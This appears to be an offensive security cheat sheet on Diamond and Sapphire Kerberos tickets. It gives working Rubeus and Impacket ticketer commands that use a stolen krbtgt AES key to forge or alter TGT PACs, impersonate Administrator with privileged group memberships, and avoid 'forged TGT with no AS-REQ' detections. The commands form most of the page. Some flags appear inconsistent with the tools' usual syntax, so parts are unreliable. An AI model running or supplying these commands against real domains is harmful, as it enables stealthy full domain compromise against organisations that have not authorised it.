# Diamond & Sapphire Tickets

Diamond and Sapphire tickets evade "forged TGT with no AS-REQ" detections by requesting a **legitimate TGT** from the KDC first, then modifying or swapping its PAC using the `krbtgt` key.

---

## 1. Diamond Ticket

### How It Works
1. Requests a real TGT from the KDC for a normal account (`AS-REQ` / `AS-REP` logged normally).
2. Decrypts the TGT's PAC using `<KRBTGT_AES256>`, adds privileged group RIDs (`512,513,518,519,520`), and re-signs both KDC and Server checksums.

### Prerequisites
- Valid domain user credentials (or hash/AES key) to request the initial TGT.
- `krbtgt` AES-256 key (`<KRBTGT_AES256>`).

{% tabs %}
{% tab title="Windows (Rubeus)" %}
```cmd
Rubeus.exe diamond /user:<USER> /password:'<PASSWORD>' /enctype:aes256 \
  /ticketuser:Administrator /ticketid:500 /groups:512,513,518,519,520 \
  /krbkey:<KRBTGT_AES256> /ptt
```
{% endtab %}
{% tab title="Linux (Impacket ticketer)" %}
```bash
# Impacket ticketer supports Diamond Ticket via -request + -user + -password
impacket-ticketer -request -user <USER> -password '<PASSWORD>' \
  -aesKey <KRBTGT_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -impersonate Administrator Administrator
export KRB5CCNAME=Administrator.ccache
```
{% endtab %}
{% endtabs %}

---

## 2. Sapphire Ticket Note

A **Sapphire Ticket** improves on Diamond by using **S4U2Self + U2U** to obtain an authentic, KDC-generated PAC for the target admin user (`Administrator`), then embedding *that exact PAC* into the TGT—preserving real account metadata (SIDs, display name, logon scripts) that defenders inspect.

```bash
# Impacket ticketer Sapphire mode (-request + -impersonate without manual PAC edits)
impacket-ticketer -request -user <USER> -password '<PASSWORD>' \
  -aesKey <KRBTGT_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -impersonate Administrator -extra-pac Administrator
```

